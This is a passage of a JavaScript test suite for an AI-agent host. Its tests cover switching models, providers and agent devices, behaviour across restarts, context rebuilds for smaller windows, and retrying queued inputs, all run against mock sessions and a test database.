      persistedContent: JSON.stringify({ text: inputText, images: [{ url: imagePath, originalName: imageName }], files: [] }),
    },
  });
  await settleUntil(() => r.h.queue.projection(id).recovery?.kind === 'active-turn' && !r.h.queue.isTurnRunning(id),
    'persisted shared input did not reach active-turn recovery');
  const projection = () => r.h.queue.projection(id);
  assert.equal(projection().recovery.item.clientId, failedId);
  const row = clientId => r.db.db.prepare('SELECT content, rewind_at FROM messages WHERE session_id = ? AND client_id = ?').get(id, clientId);
  assert.ok(row(failedId));
  return { r, id, invoke, projection, records, row, text, imageName, inputText, failedId, sameTextId,
    reopenAttempts, unconfirmedWrites, refusalMessage };
}

for (const scenario of ['image-and-text', 'image-only', 'fresh', 'stop', 'unknown', 'rejected', 'thrown']) {
  test(`Host shared Codex manual reroute: ${scenario}`, async t => {
    const f = await releasedSharedCodexRetry(t, scenario);
    const { r, id, invoke, projection, records, row, text, imageName, inputText, failedId, sameTextId } = f;
    if (scenario === 'unknown') {
      assert.equal(f.unconfirmedWrites, 1);
      assert.equal(f.reopenAttempts, 0);
      assert.match(projection().error, /acknowledgement missing/);
      assert.equal(Boolean(projection().autoResumePending), false);
      assert.equal(row(failedId).rewind_at, null);
      assert.equal(records.length, 0);
      return;
    }

    assert.match(projection().error, /REMOTE_AGENT_INVALID/);
    assert.ok(projection().error.includes(f.refusalMessage));
    assert.equal(f.reopenAttempts, 1);
    const staged = await invoke('/api/sessions/switch-agent', {
      sessionId: id, targetAgentKind: 'claude-code', model: 'small', providerId: 'prov-b', options: { agentDeviceId: null },
    });
    assert.equal(staged.body.deferred, true);
    assert.equal(r.selection.projectIntent(id)?.targetAgentKind, 'claude-code');
    assert.equal(records.length, 0);
    if (scenario === 'stop') {
      assert.equal((await invoke('/api/input/stop', { sessionId: id })).status, 200);
      assert.equal(projection().recovery, null);
      assert.equal(records.length, 0);
      return;
    }

    const fresh = scenario === 'fresh';
    const freshId = 'fresh-input';
    const action = fresh
      ? await invoke('/api/input/enqueue', { sessionId: id, item: { clientId: freshId, text } })
      : await invoke('/api/input/retry-last-error', { sessionId: id, ownerConfirmed: true, confirmedRecoveryClientId: failedId });
    assert.equal(action.status, 200);
    const failedAgain = scenario === 'rejected' || scenario === 'thrown';
    await settleUntil(() => failedAgain ? projection().recovery?.kind === 'active-turn' && projection().recovery.item.clientId !== failedId
      : r.h.maker.getSession(id)?.sent.length === 1, 'rerouted input did not settle');
    assert.equal(records.length, 1);
    const live = r.h.maker.getSession(id);
    assert.equal(live.agentKind, 'claude-code');
    assert.equal(live.sent.length, failedAgain ? 0 : 1);
    const blocks = typeof records[0] === 'string' ? [{ type: 'text', text: records[0] }] : records[0];
    const combined = blocks.filter(block => block.type === 'text').map(block => block.text).join('\n');
    assert.equal(combined.split(text).length - 1, fresh ? 3 : inputText ? 2 : 1, 'only the replayed row is omitted');
    assert.equal(combined.includes(imageName), fresh, 'the failed image reference belongs only to full history');
    assert.match(combined, /work successful-turn/);
    assert.equal(blocks.filter(block => block.type === 'image').length, fresh ? 0 : 1);
    assert.equal(row(sameTextId).content, text);
    assert.equal(row(sameTextId).rewind_at, null);
    if (failedAgain) {
      const retry = projection().recovery.item;
      assert.notEqual(retry.clientId, failedId);
      assert.equal(retry.retrySourceClientId, failedId);
      assert.equal(retry.supersedesUserClientId, failedId);
      assert.ok(row(retry.clientId));
      assert.equal(row(failedId).rewind_at === null, scenario === 'rejected');
    } else {
      if (fresh) assert.equal(row(freshId).content, text);
      live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
      await settleUntil(() => !r.h.queue.isTurnRunning(id), 'rerouted turn did not finish');
    }
  });
}

for (const readFirst of [true, false]) {
  test(`Host local model restart: ${readFirst ? 'read before sending' : 'send directly'} consumes the explicit pick once`, async t => {
    const r = await modelChangeRuntime(t);
    const sessionId = 'restart-pick';
    await r.createTask(sessionId);
    await r.runTurn(sessionId, 'initial');
    const picked = await r.invoke('/api/sessions/set-model', { sessionId, model: 'small', providerId: 'prov-a' });
    assert.equal(picked.body.pendingUntilSend, true);
    assert.equal(r.row(sessionId).model, 'big');
    await r.h.maker.closeSession(sessionId);
    r.restart();
    if (readFirst) {
      const { body } = await r.invoke('/api/sessions/agent-switch-intent', { sessionId });
      assert.equal(body?.model, 'small');
      assert.equal(body.providerId, 'prov-a');
      assert.equal(r.row(sessionId).model, 'big');
    }
    const live = await r.runTurn(sessionId, 'after-restart');
    assert.equal(live.options.model, 'small');
    assert.equal(r.row(sessionId).model, 'small');
    assert.equal(r.row(sessionId).pending_model_choice, null);
    r.restart();
    assert.equal((await r.invoke('/api/sessions/agent-switch-intent', { sessionId })).body, null);
    assert.equal(r.userRows(sessionId).length, 2);
  });
}

for (const [agentDeviceId, next] of [['device-b', 'share:abc'], ['share:abc', 'device-b']]) {
  test(`Host task switch: a local task continues on ${agentDeviceId}, moves to ${next} and comes back, and a model that target does not offer changes nothing`, async t => {
    const offered = [];
    const r = await modelChangeRuntime(t, {
      queue: { supportsDeviceAgent: true, renewSharedModelTask: async () => false },
      describeAgentDevice: id => id === null ? 'cloud-host' : 'studio',
      agentLocation: {
        captureAccess: () => () => {},
        prepareAccess: async () => () => {},
        async readRuntimeCatalog(id, kind, model, providerId) {
          offered.push([id, kind, model, providerId]);
          if (model !== 'remote-model') throw new Error('[MODEL_SELECTION_UNAVAILABLE] not offered');
          return { stale: false, views: [{ id: 'remote-provider', connected: true, agents: ['claude-code'], source: 'user',
            remoteInvocationEnabled: true, routing: { 'claude-code': {} }, models: { 'claude-code': [switchModel('remote-model')] } }] };
        },
      },
    });
    const realCreate = r.h.maker.createSession.bind(r.h.maker);
    r.h.maker.createSession = async (opts, ...rest) => Object.assign(await realCreate(opts, ...rest), { agentDeviceId: opts.agentDeviceId ?? null });
    const id = 'switch-remote';
    const send = async clientId => {
      const before = r.h.maker.sessions.get(id);
      await r.h.queue.enqueue(id, { clientId, text: `work ${clientId}` });
      await waitFor(() => r.h.queue.projection(id).error || r.h.maker.sessions.get(id)?.sent.some(text => String(text).includes(`work ${clientId}`)));
      assert.equal(r.h.queue.projection(id).error, null);
      const session = r.h.maker.sessions.get(id);
      assert.notEqual(session, before);
      session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
      await waitFor(() => !r.h.queue.projection(id).active);
      return session;
    };
    await r.createTask(id);
    await send('local');
    const to = (model, providerId, target) => r.selection.switchAgent({
      sessionId: id, targetAgentKind: 'claude-code', model, providerId, agentDeviceId: target });
    await assert.rejects(to('missing-model', 'remote-provider', agentDeviceId), /MODEL_SELECTION_UNAVAILABLE/);
    assert.deepEqual([r.row(id).agent_device_id, r.row(id).model], [null, 'big']);
    await to('remote-model', 'remote-provider', agentDeviceId);
    const remote = await send('remote');
    assert.deepEqual([r.row(id).agent_device_id, r.row(id).model, r.row(id).provider_id], [agentDeviceId, 'remote-model', 'remote-provider']);
    assert.deepEqual([remote.options.agentDeviceId, remote.options.model], [agentDeviceId, 'remote-model']);
    await to('remote-model', 'remote-provider', next);
    const moved = await send('moved');
    assert.deepEqual([r.row(id).agent_device_id, moved.options.agentDeviceId], [next, next]);
    assert.deepEqual([...new Set(offered.map(([target]) => target))], [agentDeviceId, next]);
    await to('small', 'prov-a', null);
    const local = await send('back');
    assert.deepEqual([r.row(id).agent_device_id, r.row(id).model, local.options.agentDeviceId ?? null], [null, 'small', null]);
    assert.equal(r.userRows(id).length, 4);
  });
}

test('Host local model restart: a newer pick wins over stale cancellation and a cold cancellation persists', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'restart-latest';
  await r.createTask(id);
  await r.selection.setModel(id, 'small', 'prov-a');
  const previous = r.selection;
  r.restart();
  const profiles = await r.selection.readSessionRuntimeProfiles(id);
  assert.equal(profiles.effective.model, 'big');
  assert.equal(profiles.pendingMutation?.profile.model, 'small');
  await r.selection.setModel(id, 'big', 'prov-a');
  await previous.pendingSwitches.clear(id);
  r.restart();
  assert.equal((await r.selection.readIntent(id))?.model, 'big');
  r.restart();
  await r.selection.pendingSwitches.clear(id);
  r.restart();
  assert.equal(await r.selection.readIntent(id), null);
  assert.equal(r.row(id).pending_model_choice, null);
});

test('Host local model restart: the selected source must still offer the exact model before dispatch', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'restart-withdrawn';
  await r.createTask(id);
  await r.selection.setModel(id, 'small', 'prov-a');
  r.restart();
  r.withdraw('small');
  r.views.current.push({ ...switchViews('claude-code')[0], id: 'prov-b' });
  await r.h.queue.enqueue(id, { clientId: 'withdrawn', text: 'after restart' });
  await waitFor(() => r.h.queue.projection(id).error);
  assert.match(r.h.queue.projection(id).error, /MODEL_SELECTION_UNAVAILABLE/);
  assert.deepEqual(r.h.queue.projection(id).recovery, { kind: 'queue-head', clientId: 'withdrawn' });
  assert.equal(r.userRows(id).length, 0);
  assert.equal(r.row(id).model, 'big');
  r.restart();
  assert.equal((await r.selection.readIntent(id))?.providerId, 'prov-a');
});

test('Host local model restart: a temporary configuration and a shared controller do not become owner preferences', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'restart-ephemeral';
  await r.createTask(id);
  await r.selection.switchAgent({ sessionId: id, targetAgentKind: 'claude-code', model: 'small', providerId: 'prov-a', configStaged: true });
  assert.equal(r.selection.projectIntent(id)?.model, 'small');
  r.restart();
  assert.equal(await r.selection.readIntent(id), null);
  const result = await runDeviceLinkInvokeContext({
    controllerDeviceId: 'guest', channel: 'maker:set-model', sharedTask: {
      author: { sessionId: id }, isCurrent: () => true, authorize: op => op === 'agent.configure',
    },
  }, () => r.selection.setModel(id, 'small', 'prov-a'));
  assert.equal(result.pendingUntilSend, true);
  r.restart();
  assert.equal(await r.selection.readIntent(id), null);
  assert.equal(r.row(id).pending_model_choice, null);
});

test('Host local model restart: an account boundary and a desktop hold protect the saved choice', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'restart-owner';
  await r.createTask(id);
  await r.selection.setModel(id, 'small', 'prov-a');
  const saved = r.row(id).pending_model_choice;
  const userDataDir = path.join(r.db.root, 'profile');
  const pendingRead = r.selection.readIntent(id);
  configureHostOwner({ userDataDir, ownerId: 'another-owner' });
  await assert.rejects(pendingRead, { code: 'PRECONDITION_FAILED' });
  assert.equal(await r.selection.readIntent(id), null);
  configureHostOwner({ userDataDir, ownerId: 'owner-recovery' });
  assert.equal((await r.selection.readIntent(id))?.model, 'small');
  r.h.queue.holdForDesktop('desktop owns the profile');
  await assert.rejects(r.selection.setModel(id, 'big', 'prov-a'), { code: 'PRECONDITION_FAILED' });
  assert.equal(r.row(id).pending_model_choice, saved);
});

test('Host local model restart: an effort change after restart keeps the pending model with the new effort', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'restart-axis';
  await r.createTask(id);
  for (const model of r.views.current[0].models['claude-code']) {
    model.efforts = ['low', 'high'];
    model.defaultEffort = 'low';
    model.supportsFastMode = true;
  }
  await r.runTurn(id, 'initial');
  const picked = await r.invoke('/api/sessions/set-model', {
    sessionId: id, model: 'small', providerId: 'prov-a', selection: { effort: 'low', fastMode: false },
  });
  assert.equal(picked.body.pendingUntilSend, true);
  await r.h.maker.closeSession(id);
  r.restart();
  await r.invoke('/api/sessions/set-effort', { sessionId: id, effort: 'high' });
  await r.invoke('/api/sessions/set-fast-mode', { sessionId: id, fastMode: true });
  const intent = (await r.invoke('/api/sessions/agent-switch-intent', { sessionId: id })).body;
  assert.equal(intent?.model, 'small');
  assert.equal(intent?.effort, 'high');
  assert.equal(intent?.fastMode, true);
  assert.equal(r.row(id).model, 'big');
  const live = await r.runTurn(id, 'after-restart');
  assert.equal(live.options.model, 'small');
  assert.equal(live.options.effort, 'high');
  assert.equal(live.options.fastMode, true);
  assert.equal(r.row(id).model, 'small');
  assert.equal(r.row(id).effort, 'high');
  assert.equal(r.row(id).fast_mode, 1);
  assert.equal(r.row(id).pending_model_choice, null);
});

test('owner dispatch rebuilds Claude and hot Pi on the host-verified window and keeps an unverifiable Pi route', async t => {
  for (const [agent, target, finalWindow, rebuild, missingOldWindow] of [
    ['claude-code', 'small', undefined, true],
    ['pi', 'big-alternate', 100_000, true],
    ['pi', 'small', 0, false],
    ['claude-code', 'display-only', undefined, false],
    ['claude-code', 'display-only', undefined, false, true],
    ['claude-code', 'small', undefined, true, true],
  ]) {
    await t.test(`${agent} to ${target} (native window ${finalWindow}, old metadata missing ${!!missingOldWindow})`, async t => {
      const r = await modelChangeRuntime(t, { agent });
      const id = 'owner-window';
      const handoffs = [];
      const setHandoff = r.handoffs.set;
      r.handoffs.set = (sessionId, handoff, generation) => {
        handoffs.push(handoff);
        setHandoff(sessionId, handoff, generation);
      };
      if (!r.views.current[0].models[agent].some(model => model.id === target)) r.views.current[0].models[agent].push(switchModel(target));
      await r.createTask(id);
      const initial = await r.runTurn(id, 'owner-initial', { contextTokens: 95_000, contextWindow: 200_000 });
      let liveWindow = 200_000;
      initial.getUsageSnapshot = () => ({ contextTokens: 95_000, contextWindow: liveWindow });
      if (missingOldWindow) {
        const old = r.views.current[0].models[agent].find(model => model.id === 'big');
        old.contextWindowVerified = false;
      }
      if (agent === 'pi') {
        initial.previewModelSwitch = async () => ({ action: 'hot', windowVerified: false });
        const setModel = initial.setModel.bind(initial);
        initial.setModel = async (...args) => { await setModel(...args); liveWindow = finalWindow; };
      }
      await r.db.persistMessage(id, { role: 'assistant', clientId: 'window-history',
        content: 'Prior output '.repeat(9_000) });
      assert.equal((await r.selectFromPhone(id, target)).body.pendingUntilSend, true);
      const intent = r.selection.pendingSwitches.get(id);
      assert.equal(intent.deviceLinkModelSelectionOrigin, 'owner');
      const next = 'next '.repeat(9_000);
      await r.h.queue.enqueue(id, { clientId: 'owner-next', text: next });
      await waitFor(() => r.h.queue.projection(id).error
        || r.h.maker.getSession(id)?.sent.some(text => typeof text === 'string' && text.endsWith(next)));
      const saved = r.row(id);
      if (rebuild) {
        assert.equal(saved.model, target);
        assert.equal(saved.sdk_session_id, null);
        assert.equal(saved.context_tokens, 0);
        assert.deepEqual(r.rebuilds(id).map(marker => marker.handoffCoverage), ['condensed']);
        assert.notEqual(r.h.maker.getSession(id), initial);
        assert.equal(handoffs.length, 1);
        const [handoff] = handoffs;
        assert.match(handoff, /owner-initial/);
        assert.ok(r.h.maker.getSession(id).sent[0].includes(handoff));
        assert.ok(handoff.length > 16_000, 'use the verified window instead of the unknown-window text limit');
        assert.ok(estimateHandoffTokens(handoff) <= 20_000, 'leave room for the next input');
      } else if (agent === 'claude-code') {
        assert.equal(saved.model, target);
        assert.equal(saved.sdk_session_id, 'native-owner-initial');
        assert.deepEqual(r.rebuilds(id), []);
        assert.deepEqual(handoffs, []);
        assert.ok(!r.h.queue.projection(id).error);
        assert.ok(r.h.maker.getSession(id).sent.some(text => typeof text === 'string' && text.endsWith(next)));
      } else {
        assert.equal(saved.model, 'big');
        assert.equal(saved.sdk_session_id, 'native-owner-initial');
        assert.equal(saved.context_tokens, 95_000);
        assert.deepEqual(r.rebuilds(id), []);
        assert.deepEqual(handoffs, []);
        assert.match(JSON.stringify(r.h.queue.projection(id).error), /window/i);
        assert.equal(initial.sent.length, 1);
      }
    });
  }
});

test('remote Pi skill preparation verifies an owner route without a catalog window against the final runtime window', async t => {
  for (const finalWindow of [200_000, 0]) {
    await t.test(`final runtime window ${finalWindow}`, async t => {
      const r = await modelChangeRuntime(t, { agent: 'pi' });
      const id = 'owner-prewarm-window';
      await r.createTask(id);
      const runtime = await r.runTurn(id, 'pi-prewarm-native', { contextTokens: 95_000, contextWindow: 200_000 });
      runtime.getUsageSnapshot = () => ({ contextTokens: 95_000, contextWindow: runtime.model === 'big' ? 200_000 : finalWindow });
      runtime.previewModelSwitch = async () => ({ action: 'hot', windowVerified: false });
      r.views.current[0].models.pi.push(switchModel('display-only'));
      assert.equal((await r.selectFromPhone(id, 'display-only')).body.pendingUntilSend, true);
      const preparation = r.h.queue.preparePiSkillRuntime(id, r.db.root, {
        applyPendingOwnerSelection: true, expectedPiModel: 'display-only',
      });
      if (finalWindow > 0) {
        await preparation;
        assert.equal(r.row(id).model, 'display-only');
        assert.equal(r.h.maker.getSession(id), runtime);
        assert.equal(runtime.model, 'display-only');
      } else {
        await assert.rejects(preparation, { code: 'MODEL_WINDOW_TARGET_CONTEXT_UNKNOWN' });
        assert.equal(r.row(id).model, 'big');
        assert.ok(!r.h.maker.getSession(id), 'retire the runtime whose final window could not be verified');
      }
      assert.equal(r.row(id).sdk_session_id, 'native-pi-prewarm-native');
      assert.equal(runtime.sent.length, 1);
      assert.deepEqual(r.rebuilds(id), []);
    });
  }
});

test('remote Pi skill preparation refuses ineligible tasks before applying the pick', async t => {
  for (const condition of ['review', 'workdir', 'remote host', 'agent device', 'Orca', 'busy', 'wrong model', 'wrong harness']) {
    await t.test(condition, async t => {
      const r = await modelChangeRuntime(t, { agent: 'pi' });
      const id = 'prewarm-admission';
      await r.createTask(id);
      await r.selectFromPhone(id, 'small');
      const assignments = {
        review: ["source = ?", 'review'],
        'remote host': ["remote_host_id = ?", 'remote'],
        'agent device': ["agent_device_id = ?", 'device'],
        Orca: ["orca_role = ?", 'lead'],
      };
      if (assignments[condition]) {
        const [assignment, value] = assignments[condition];
        r.db.db.prepare(`UPDATE sessions SET ${assignment} WHERE id = ?`).run(value, id);
      }
      if (condition === 'wrong harness') await r.selection.pendingSwitches.set(id, { targetAgentKind: 'claude-code', model: 'small' });
      if (condition === 'busy') {
        const live = await r.h.maker.createSession({ id, agentKind: 'pi', model: 'big', workingDir: r.db.root });
        live.running = true;
      }
      const snapshot = r.row(id);
      await assert.rejects(r.h.queue.preparePiSkillRuntime(id, condition === 'workdir' ? '/different/project' : r.db.root, {
        applyPendingOwnerSelection: true, expectedPiModel: condition === 'wrong model' ? 'big' : 'small',
      }), { code: 'PRECONDITION_FAILED' });
      assert.equal(r.row(id).model, snapshot.model);
      assert.equal(r.row(id).provider_id, snapshot.provider_id);
      assert.equal(r.row(id).sdk_session_id, snapshot.sdk_session_id);
      assert.equal(r.selection.projectIntent(id)?.model, 'small');
    });
  }
});

test('remote Pi skill preparation lands a locally staged Pi switch and retires the old engine', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'local-pi-switch';
  r.views.current = [{ ...switchViews('claude-code')[0], agents: ['claude-code', 'pi'],
    routing: { 'claude-code': {}, pi: {} }, models: { 'claude-code': [switchModel('big')], pi: [switchModel('small')] } }];
  await r.createTask(id);
  const original = await r.runTurn(id, 'legacy-prewarm-native');
  const switchResult = await r.selection.switchAgent({ sessionId: id, targetAgentKind: 'pi', model: 'small', providerId: 'prov-a' });
  assert.equal(switchResult.deferred, true);
  assert.equal(r.selection.pendingSwitches.get(id).deviceLinkModelSelectionOrigin, undefined);
  await r.h.queue.preparePiSkillRuntime(id, r.db.root, {
    applyPendingOwnerSelection: true, expectedPiModel: 'small',
  });
  assert.equal(r.row(id).model, 'small');
  assert.equal(r.row(id).agent_kind, 'pi');
  assert.equal(r.row(id).sdk_session_id, null);
  assert.notEqual(r.h.maker.getSession(id), original);
  assert.equal(r.h.maker.getSession(id).agentKind, 'pi');
  assert.deepEqual(r.h.maker.getSession(id).sent, []);
  assert.equal(r.selection.projectIntent(id), null);
});

test('a desktop hold during cold Pi window verification refuses the send before route or history writes', async t => {
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  const id = 'cold-pi-hold';
  await r.createTask(id);
  r.views.current.push({ ...switchViews('pi')[0], id: 'prov-b' });
  await r.runTurn(id, 'before-hold', { contextTokens: 95_000, contextWindow: 200_000 });
  await r.h.maker.closeSession(id);
  await r.selectFromPhone(id, 'small', 'prov-b');
  const before = r.row(id);
  r.db.db.exec(`CREATE TABLE route_writes(fields TEXT);
    CREATE TRIGGER record_route_update AFTER UPDATE OF model, provider_id, sdk_session_id ON sessions
    WHEN NEW.id = 'cold-pi-hold' BEGIN INSERT INTO route_writes VALUES ('update'); END;`);
  let started, release;
  const entered = new Promise(resolve => { started = resolve; });
  const paused = new Promise(resolve => { release = resolve; });
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async (opts, signal) => {
    started();
    await paused;
    signal?.throwIfAborted();
    r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('late-native-id', id);
    const live = await create(opts);
    live.getUsageSnapshot = () => ({ contextTokens: 95_000, contextWindow: 200_000 });
    live.previewModelSwitch = async () => ({ action: 'hot', windowVerified: true });
    return live;
  };
  await r.h.queue.enqueue(id, { clientId: 'during-hold', text: 'next' });
  await entered;
  r.h.queue.holdForDesktop('fixture desktop holds the profile');
  release();
  await waitFor(() => r.h.queue.projection(id).error || r.h.maker.getSession(id)?.sent.length);
  assert.deepEqual(r.db.db.prepare('SELECT * FROM route_writes').all(), []);
  const after = r.row(id);
  assert.deepEqual([after.model, after.provider_id, after.sdk_session_id], [before.model, before.provider_id, before.sdk_session_id]);
  assert.deepEqual(r.rebuilds(id), []);
  assert.equal(r.selection.projectIntent(id)?.model, 'small');
  assert.match(JSON.stringify(r.h.queue.projection(id).error), /fixture desktop holds the profile/);
  assert.equal(r.h.maker.getSession(id), null);
});

test('model change at send: a released task with usage at danger rebuilds before the smaller window lands', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('danger');
  const first = await r.runTurn('danger', 'danger-1', { contextTokens: 95_000, contextWindow: 200_000 });
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  await r.h.maker.closeSession('danger');
  const picked = await r.selection.setModel('danger', 'small', undefined, undefined, undefined);
  assert.equal(picked.pendingUntilSend, true);
  assert.equal(r.row('danger').model, 'big', 'the pick waits for the send');
  await r.h.queue.enqueue('danger', { clientId: 'danger-2', text: 'next' });
  await waitFor(() => { const next = r.h.maker.sessions.get('danger'); return next && next !== first && next.sent.length === 1; });
  assert.equal(r.row('danger').model, 'small');
  const rebuilt = r.rebuilds('danger');
  assert.equal(rebuilt.length, 1, 'the context was rebuilt for the smaller window');
  assert.equal(rebuilt[0].reason, 'model-window-switch');
  const next = r.h.maker.sessions.get('danger');
  assert.equal(next.options.model, 'small');
  assert.equal(next.options.resumeSessionId, undefined, 'the new runtime does not resume the rebuilt context');
});

test('model change at send: a task with no usage takes the smaller window with no rebuild', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('empty');
  await r.selection.setModel('empty', 'small', undefined, undefined, undefined);
  await r.h.queue.enqueue('empty', { clientId: 'empty-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('empty')?.sent.length === 1);
  assert.equal(r.row('empty').model, 'small');
  assert.equal(r.rebuilds('empty').length, 0);
  assert.equal(r.h.maker.sessions.get('empty').options.model, 'small');
});

const sameEngineLandingFailure = async (r, id) => {
  await r.createTask(id);
  await r.selection.setModel(id, 'small', undefined, undefined, undefined);
  r.withdraw('small');
  await r.h.queue.enqueue(id, { clientId: `${id}-1`, text: 'first' });
  await waitFor(() => r.h.queue.projection(id).error);
  const projection = r.h.queue.projection(id);
  assert.match(projection.error, /^\[[A-Z_]+\] /, 'the typed error, as the desktop shows it');
  assert.deepEqual(projection.recovery, { kind: 'queue-head', clientId: `${id}-1` });
  assert.deepEqual(projection.pendingQueue.map(item => item.clientId), [`${id}-1`], 'the input stays at the head');
  assert.equal(await r.h.queue.inputStatus(id, `${id}-1`), 'interrupted');
  assert.equal(r.userRows(id).length, 0, 'no user row before the pick lands');
  assert.equal(r.row(id).model, 'big');
  assert.equal(r.selection.projectIntent(id)?.model, 'small', 'the pick stays pending');
  assert.equal(r.h.maker.sessions.get(id)?.sent.length ?? 0, 0, 'nothing reached a runtime');
  return projection;
};

test('Pi reselects a withdrawn model before retrying the queued input', async t => {
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  const id = 'pi-reselect';
  await r.createTask(id);
  await r.runTurn(id, 'initial');
  const target = { ...switchViews('pi')[0], id: 'prov-b', models: { pi: [switchModel('small')] } };
  r.views.current = [{ ...switchViews('pi')[0], models: { pi: [switchModel('big')] } }, target];
  await r.selection.setModel(id, 'small', 'prov-b');
  assert.deepEqual([r.selection.projectIntent(id).providerId, r.selection.projectIntent(id).model], ['prov-b', 'small']);
  target.models.pi = [switchModel('big-alternate')];
  await r.h.queue.enqueue(id, { clientId: 'next', text: 'next' });
  await waitFor(() => r.h.queue.projection(id).error);
  assert.match(r.h.queue.projection(id).error, /MODEL_SELECTION_UNAVAILABLE/);
  assert.deepEqual(r.h.queue.projection(id).recovery, { kind: 'queue-head', clientId: 'next' });
  assert.equal(r.userRows(id).length, 1);
  const live = r.h.maker.getSession(id);
  live.getUsageSnapshot = () => ({ contextTokens: 0, contextWindow: SWITCH_WINDOWS[live.model] });
  live.previewModelSwitch = async () => ({ action: 'hot', windowVerified: true, targetContextWindow: 300_000 });
  await r.selection.setModel(id, 'big-alternate', 'prov-b');
  await r.h.queue.retryLastError(id);
  await waitFor(() => r.userRows(id).length === 2 || r.h.queue.projection(id).error);
  assert.equal(r.h.queue.projection(id).error ?? null, null);
  assert.deepEqual([r.row(id).provider_id, r.row(id).model], ['prov-b', 'big-alternate']);
  assert.equal(r.h.maker.getSession(id).sent.length, 2);
});

test('model change at send: a same-engine landing failure keeps the input at the queue head and the pick pending; switching back and retrying sends it', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await sameEngineLandingFailure(r, 'land-back');
  await r.selection.setModel('land-back', 'big', undefined, undefined, undefined);
  await r.h.queue.retryLastError('land-back');
  await waitFor(() => r.h.maker.sessions.get('land-back')?.sent.length === 1);
  assert.equal(r.row('land-back').model, 'big');
  assert.equal(r.h.maker.sessions.get('land-back').options.model, 'big');
  assert.equal(r.userRows('land-back').length, 1, 'the input is written once, when it is sent');
  assert.equal(r.h.queue.projection('land-back').error ?? null, null);
  assert.equal(r.selection.projectIntent('land-back') ?? null, null, 'the landed intent is spent');
});

test('model change at send: a same-engine landing failure is left by discarding the input; the pick stays for the next send', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await sameEngineLandingFailure(r, 'land-drop');
  await r.h.queue.remove('land-drop', 'land-drop-1');
  const projection = r.h.queue.projection('land-drop');
  assert.deepEqual(projection.pendingQueue, []);
  assert.equal(projection.error ?? null, null);
  assert.equal(projection.recovery ?? null, null);
  assert.equal(r.userRows('land-drop').length, 0);
  assert.equal(r.selection.projectIntent('land-drop')?.model, 'small', 'discarding the input does not cancel the pick');
  r.restoreModels();
  await r.h.queue.enqueue('land-drop', { clientId: 'land-drop-2', text: 'second' });
  await waitFor(() => r.h.maker.sessions.get('land-drop')?.sent.length === 1);
  assert.equal(r.row('land-drop').model, 'small');
  assert.equal(r.userRows('land-drop').length, 1);
});

for (const [label, fields] of [
  ['model and source', ['model', 'provider_id']],
  ['effort', ['effort']],
  ['Fast', ['fast_mode']],
]) {
  test(`L342 send-time credential deferral keeps committed ${label}`, async t => {
    const r = await modelChangeRuntime(t);
    const id = 'l342-early-write';
    const models = ['big', 'small'].map(model => ({ ...switchModel(model),
      efforts: ['medium', 'high'], defaultEffort: 'medium', supportsFastMode: true }));
    r.views.current = ['prov-a', 'prov-b'].map(id => ({
      ...switchViews('claude-code')[0], id, models: { 'claude-code': models },
    }));
    await r.createTask(id);
    await r.selection.setEffort(id, 'high');
    const live = await r.runTurn(id, 'initial');
    const committed = fields.map(field => r.row(id)[field]);
    const selection = { effort: 'medium', fastMode: true };
    const pick = await r.selection.setModel(id, 'small', 'prov-b', undefined, selection);
    assert.equal(pick.pendingUntilSend, true);
    assert.deepEqual(fields.map(field => r.row(id)[field]), committed, 'ordinary staging only previews');
    live.requiresModelSwitchRebuild = async () => { live.running = true; return true; };
    await r.h.queue.enqueue(id, { clientId: 'next', text: 'next' });
    await settleUntil(() => r.selection.hasPendingCredentialSwitch(id), 'the queued send hits the busy rebuild');
    assert.deepEqual(fields.map(field => r.row(id)[field]), committed, 'busy deferral leaves this field committed');
    assert.equal(getSessionProvider(id), 'prov-a');
    assert.equal(r.userRows(id).length, 1, 'the second input has not been accepted');
  });
}


test('L342 the send that discovers busy credential deferral resumes after a rollback', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'l342-resume-queued-send';
  const models = ['big', 'small'].map(model => ({ ...switchModel(model), efforts: ['medium'], defaultEffort: 'medium' }));
  r.views.current = ['prov-a', 'prov-b'].map(id => ({
    ...switchViews('claude-code')[0], id, models: { 'claude-code': models },
  }));
  await r.createTask(id);
  const live = await r.runTurn(id, 'initial');
  const picked = await r.selection.setModel(id, 'small', 'prov-b', undefined, { effort: 'medium', fastMode: false });
  assert.equal(picked.pendingUntilSend, true);
  live.requiresModelSwitchRebuild = async () => { live.running = true; return true; };
  await r.h.queue.enqueue(id, { clientId: 'next', text: 'next' });
  const projection = () => r.h.queue.projection(id);
  await settleUntil(() => projection().credentialSwitchWait || projection().error, 'the busy send reaches the coordinator');
  assert.equal(projection().error ?? null, null, 'a pending credential choice is a wait, not a failed input');
  assert.equal(projection().credentialSwitchWait?.clientId, 'next');
  assert.equal(r.userRows(id).length, 1);
  r.db.db.exec(`CREATE TEMP TRIGGER reject_credential_landing BEFORE UPDATE OF provider_id ON sessions
    WHEN NEW.provider_id = 'prov-b' BEGIN SELECT RAISE(ABORT, 'fixture rollback'); END`);
  live.running = false;
  await r.selection.onTurnSettled(id);
  await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('next'), 'settlement wakes the same queued input');
  assert.equal(r.h.maker.getSession(id).options.providerId, 'prov-a');
  assert.equal(r.row(id).model, 'big');
  assert.equal(r.userRows(id).length, 2);
});

test('L342 N6 config-follow waits for the send without registering a user credential notice', async t => {
  const diagnostics = [];
